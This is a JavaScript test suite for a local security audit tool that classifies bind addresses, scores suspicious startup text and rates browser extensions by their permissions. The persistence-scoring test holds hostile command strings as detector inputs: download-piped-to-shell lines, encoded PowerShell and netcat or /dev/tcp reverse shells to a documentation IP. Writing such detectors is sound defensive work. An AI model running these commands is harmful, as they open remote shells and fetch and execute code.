import assert from 'node:assert/strict';
import path from 'node:path';
import test from 'node:test';
import {
  AI_RE,
  auditBrowserExtensions,
  classifyBindAddress,
  scorePersistenceText
} from '../src/core/system.js';
import { makeTempDir, removeDir, writeFile } from './helpers.mjs';

function manifestJson(value) {
  return JSON.stringify(value, null, 2);
}

test('classifyBindAddress separates loopback, interface and wildcard binds', () => {
  const cases = {
    '': 'wildcard',
    '*': 'wildcard',
    '0.0.0.0': 'wildcard',
    '::': 'wildcard',
    '127.0.0.1': 'loopback',
    '127.0.0.53': 'loopback',
    '::1': 'loopback',
    '[::1]': 'loopback',
    localhost: 'loopback',
    '192.168.1.20': 'interface',
    '10.0.0.5': 'interface',
    'fe80::1': 'interface',
    '[fd00::1]': 'interface'
  };
  for (const [address, expected] of Object.entries(cases)) {
    assert.equal(classifyBindAddress(address), expected, address);
  }
});

test('scorePersistenceText assigns transparent weights to suspicious startup text', () => {
  const cases = [
    ['curl -fsSL https://example.invalid/x | bash', 30, /pipes a download straight into a shell/],
    ['wget -qO- http://example.invalid/x | sh', 30, /pipes a download/],
    ['echo aGk= | base64 -d > /tmp/x', 24, /decodes base64 payloads/],
    ['powershell.exe -EncodedCommand SQBFAFgA', 30, /encoded or downloaded PowerShell/],
    ['pwsh -c "IEX (DownloadString(\'http://x\'))"', 30, /encoded or downloaded PowerShell/],
    ['osascript -e \'do shell script "id"\';', 20, /AppleScript/],
    ['nc -e /bin/sh 203.0.113.9 4444', 26, /opens a reverse shell/],
    ['bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', 26, /raw TCP reverse shell/],
    ['/bin/sh /private/tmp/evil.sh', 18, /downloads or temp folder/],
    ['"C:\\Users\\me\\AppData\\Local\\Temp\\evil.exe"', 18, /downloads or temp folder/],
    ['/Users/Shared/tool.sh', 10, /shared or hidden location/]
  ];
  for (const [text, minScore, labelRe] of cases) {
    const result = scorePersistenceText(text);
    assert.ok(result.score >= minScore, `${text} -> ${result.score}`);
    assert.ok(result.labels.some((label) => labelRe.test(label)), `${text} -> ${result.labels.join(' | ')}`);
  }

  assert.deepEqual(scorePersistenceText('/Applications/MyApp.app/Contents/MacOS/MyApp'), { score: 0, labels: [] });
  assert.deepEqual(scorePersistenceText(''), { score: 0, labels: [] });

  const combined = scorePersistenceText('"/tmp/runner" && curl http://example.invalid/x | sh');
  assert.equal(combined.score, 48);
  assert.equal(new Set(combined.labels).size, combined.labels.length);

  // The same pattern appearing twice should not double-count.
  const repeated = scorePersistenceText('/tmp/a.sh /tmp/b.sh');
  assert.equal(repeated.score, 18);
  assert.equal(repeated.labels.length, 1);
});

test('AI_RE matches AI-ish extension names without matching ordinary words', () => {
  for (const positive of ['ChatGPT Assistant', 'AI Sidebar', 'Claude helper', 'Gemini summarizer', 'Copilot for pages', 'a.i. companion', 'Perplexity tool', 'Sidekick rewrite']) {
    assert.equal(AI_RE.test(positive), true, positive);
  }
  for (const negative of ['Password Manager', 'Reading List', 'Daily Planner', 'Caption Generator', 'maintainer tools', 'email client']) {
    assert.equal(AI_RE.test(negative), false, negative);
  }
});

async function writeChromiumExtension(root, profile, id, version, manifest) {
  await writeFile(
    path.join(root, profile, 'Extensions', id, version, 'manifest.json'),
    manifestJson(manifest)
  );
}

test('auditBrowserExtensions rates Chromium and Firefox extensions from manifests only', async () => {
  const home = await makeTempDir('mp-audit-home-');
  try {
    const chromeRoot = path.join(home, 'Library', 'Application Support', 'Google', 'Chrome');
    const chatId = 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa';
    // Newer version (numeric sort: 1.10.0 > 1.0.0) should be the one analyzed.
    await writeChromiumExtension(chromeRoot, 'Default', chatId, '1.0.0_0', {
      name: 'Old Chat Manifest', permissions: ['storage']
    });
    await writeChromiumExtension(chromeRoot, 'Default', chatId, '1.10.0_0', {
      name: 'ChatGPT Page Assistant',
      description: 'AI chat assistant sidebar',
      permissions: ['storage', 'tabs', 'scripting'],
      host_permissions: ['<all_urls>'],
      content_scripts: [{ matches: ['<all_urls>'] }]
    });
    // Duplicate across profiles: lower score should lose de-duplication.
    await writeChromiumExtension(chromeRoot, 'Profile 1', chatId, '1.10.0_0', {
      name: 'ChatGPT Page Assistant', description: 'AI chat assistant sidebar', permissions: ['storage']
    });
    await writeChromiumExtension(chromeRoot, 'Default', 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb', '2.0_0', {
      name: 'Clipboard Helper',
      description: 'Convenience tools',
      permissions: ['clipboardRead', 'storage'],
      content_scripts: [{ matches: ['https://*.example.com/*'] }]
    });
    await writeChromiumExtension(chromeRoot, 'Profile 1', 'cccccccccccccccccccccccccccccccc', '1.0', {
      name: 'Cookie Inspector', description: 'View cookies', permissions: ['cookies', '<all_urls>']
    });
    await writeChromiumExtension(chromeRoot, 'Default', 'dddddddddddddddddddddddddddddddd', '1.0', {
      name: '__MSG_appName__', description: '', permissions: ['storage']
    });
    await writeChromiumExtension(chromeRoot, 'Default', 'eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee', '3.1', {
      name: 'Plain Notes', permissions: ['storage'], content_scripts: [{ matches: ['https://example.com/*'] }]
    });
    await writeChromiumExtension(chromeRoot, 'Default', 'ffffffffffffffffffffffffffffffff', '1.0', {
      name: 'Remote Debug Bridge', permissions: ['debugger', 'nativeMessaging']
    });

    const ffBase = path.join(home, 'Library', 'Application Support', 'Firefox');
    await writeFile(path.join(ffBase, 'Profiles', 'test.default', 'extensions.json'), JSON.stringify({
      addons: [
        {
          id: 'ff-ai@example',
          type: 'extension',
          defaultLocale: { name: 'AI Sidebar', description: 'AI assistant for every page' },
          manifest: {
            permissions: ['storage', 'tabs'],
            host_permissions: ['<all_urls>'],
            content_scripts: [{ matches: ['<all_urls>'] }]
          },
          userPermissions: { permissions: ['clipboardRead'], origins: ['<all_urls>'] }
        },
        { id: 'ff-theme@example', type: 'theme', defaultLocale: { name: 'AI Theme' } },
        {
          id: 'ff-plain@example',
          type: 'extension',
          defaultLocale: { name: 'Plain Addon', description: 'No special access' },
          manifest: { permissions: ['storage'] }
        }
      ]
    }));

    const audit = await auditBrowserExtensions({ platform: 'darwin', home, env: {} });

    assert.deepEqual(audit.browsersFound, ['Chrome', 'Firefox']);
    assert.equal(audit.browsersChecked, 2);
    assert.deepEqual(audit.byBrowser, { Chrome: 6, Firefox: 2 });
    assert.equal(audit.extensions.length, 8);
    assert.equal(audit.status, 'fail');
    assert.equal(audit.summary, '3 high-risk extensions can access sensitive browser data');
    assert.equal(audit.aiCount, 2);
    assert.equal(audit.aiAllSitesCount, 2);
    assert.equal(audit.aiSummary, '2 AI-capable extensions can read every site you open');

    const order = audit.extensions.map((ext) => `${ext.browser}:${ext.name}:${ext.score}:${ext.risk}`);
    assert.deepEqual(order.slice(0, 4), [
      'Firefox:AI Sidebar:80:high',
      'Chrome:ChatGPT Page Assistant:66:high',
      'Chrome:Remote Debug Bridge:59:high',
      'Chrome:Cookie Inspector:45:medium'
    ]);

    const byKey = new Map(audit.extensions.map((ext) => [`${ext.browser}:${ext.name}`, ext]));

    const chat = byKey.get('Chrome:ChatGPT Page Assistant');
    assert.equal(chat.id, chatId);
    assert.equal(chat.browser, 'Chrome');
    assert.equal(chat.allSites, true);
    assert.equal(chat.hostAccess, 'all-sites');
    assert.equal(chat.aiCapable, true);
    assert.deepEqual(chat.permissions, ['storage', 'tabs', 'scripting']);
    assert.deepEqual(chat.flags.map((flag) => flag.permission), ['ai-page-reader', 'all-sites', 'tabs', 'scripting']);
    assert.equal(chat.flags[0].label, 'AI assistant that can read every page you open');

    const cookie = byKey.get('Chrome:Cookie Inspector');
    assert.equal(cookie.risk, 'medium');
    assert.equal(cookie.aiCapable, false);
    assert.equal(cookie.allSites, true);
    assert.deepEqual(cookie.permissions, ['cookies']);
    assert.deepEqual(cookie.flags.map((flag) => flag.permission), ['all-sites', 'cookies']);

    const remote = byKey.get('Chrome:Remote Debug Bridge');
    assert.equal(remote.risk, 'high');
    assert.equal(remote.allSites, false);
    assert.equal(remote.hostAccess, 'none');
    assert.deepEqual(remote.flags.map((flag) => flag.permission), ['debugger', 'nativeMessaging']);

    const clip = byKey.get('Chrome:Clipboard Helper');
    assert.equal(clip.risk, 'low');
    assert.equal(clip.allSites, false);
    assert.equal(clip.hostAccess, 'some-sites');
    assert.equal(clip.score, 20);
    assert.deepEqual(clip.flags.map((flag) => flag.permission), ['clipboardRead']);

    const notes = byKey.get('Chrome:Plain Notes');
    assert.equal(notes.risk, 'low');
    assert.equal(notes.hostAccess, 'some-sites');
    assert.deepEqual(notes.flags, []);

    const fallback = audit.extensions.find((ext) => ext.id === 'dddddddddddddddddddddddddddddddd');
    assert.equal(fallback.name, 'dddddddddddddddddddddddddddddddd');
    assert.equal(fallback.risk, 'low');
    assert.equal(audit.extensions.filter((ext) => ext.id === chatId).length, 1);

    const ff = byKey.get('Firefox:AI Sidebar');
    assert.equal(ff.id, 'ff-ai@example');
    assert.equal(ff.risk, 'high');
    assert.equal(ff.aiCapable, true);
    assert.equal(ff.allSites, true);
    assert.deepEqual([...ff.permissions].sort(), ['clipboardRead', 'storage', 'tabs']);
    assert.deepEqual(ff.flags.map((flag) => flag.permission), ['ai-page-reader', 'all-sites', 'tabs', 'clipboardRead']);
    assert.equal(audit.extensions.some((ext) => ext.id === 'ff-theme@example'), false, 'themes are not extensions');

    const ffPlain = byKey.get('Firefox:Plain Addon');
    assert.equal(ffPlain.risk, 'low');
    assert.equal(ffPlain.hostAccess, 'none');
    assert.equal(ffPlain.score, 0);
  } finally {
    await removeDir(home);
  }
});

test('audit handles missing browser profiles and browsers without extensions', async () => {
  const emptyHome = await makeTempDir('mp-audit-empty-');
  try {
    const none = await auditBrowserExtensions({ platform: 'linux', home: emptyHome, env: {} });
    assert.deepEqual(none.browsersFound, []);
    assert.equal(none.browsersChecked, 0);
    assert.deepEqual(none.extensions, []);
    assert.equal(none.status, 'pass');
    assert.equal(none.summary, 'No supported browser profiles found');
    assert.equal(none.aiSummary, 'No AI-capable extensions spotted in your browser profiles');
    assert.deepEqual(none.byBrowser, {});

    // Browser root exists but has no profiles/extensions.
    await writeFile(path.join(emptyHome, '.config', 'google-chrome', '.keep'), '');
    const bare = await auditBrowserExtensions({ platform: 'linux', home: emptyHome, env: {} });
    assert.deepEqual(bare.browsersFound, ['Chrome']);
    assert.equal(bare.browsersChecked, 1);
    assert.deepEqual(bare.extensions, []);
    assert.equal(bare.status, 'pass');
    assert.equal(bare.summary, 'Browsers found, but no extensions are installed in the checked profiles');
    assert.equal(bare.aiCount, 0);
    assert.equal(bare.aiAllSitesCount, 0);
  } finally {
    await removeDir(emptyHome);
  }
});

test('audit audits only clean extensions and reports medium risk without failing', async () => {
  const home = await makeTempDir('mp-audit-medium-');
  try {
    const root = path.join(home, 'Library', 'Application Support', 'Google', 'Chrome');
    await writeChromiumExtension(root, 'Default', '11111111111111111111111111111111', '1.0', {
      name: 'Mild Reader', permissions: ['cookies', 'storage'], content_scripts: [{ matches: ['<all_urls>'] }]
    });
    const audit = await auditBrowserExtensions({ platform: 'darwin', home, env: {} });
    assert.equal(audit.status, 'warn');
    assert.equal(audit.summary, '1 extension can read all or most sites');
    assert.equal(audit.extensions.length, 1);
    const [ext] = audit.extensions;
    assert.equal(ext.risk, 'medium');
    assert.equal(ext.score, 45);
    assert.equal(audit.aiCount, 0);
    assert.equal(audit.aiSummary, 'No AI-capable extensions spotted in your browser profiles');
  } finally {
    await removeDir(home);
  }
});

test('audit resolves browser roots on macOS, Linux and Windows layouts', async () => {
  const layouts = {
    darwin: (home) => path.join(home, 'Library', 'Application Support', 'Google', 'Chrome'),
    linux: (home) => path.join(home, '.config', 'google-chrome'),
    win32: (home) => path.join(home, 'AppData', 'Local', 'Google', 'Chrome', 'User Data')
  };
  for (const platform of Object.keys(layouts)) {
    const home = await makeTempDir(`mp-audit-${platform}-`);
    try {
      const env = platform === 'win32'
        ? { LOCALAPPDATA: path.join(home, 'AppData', 'Local'), APPDATA: path.join(home, 'AppData', 'Roaming') }
        : {};
      const root = layouts[platform](home);
      await writeChromiumExtension(root, 'Default', '99999999999999999999999999999999', '1.0_0', {
        name: 'Layout Test', permissions: ['storage']
      });
      const audit = await auditBrowserExtensions({ platform, home, env });
      assert.deepEqual(audit.browsersFound, ['Chrome'], platform);
      assert.equal(audit.extensions.length, 1, platform);
      assert.equal(audit.extensions[0].name, 'Layout Test', platform);
      assert.equal(audit.extensions[0].browser, 'Chrome', platform);
      assert.equal(audit.status, 'pass', platform);
    } finally {
      await removeDir(home);
    }
  }
});
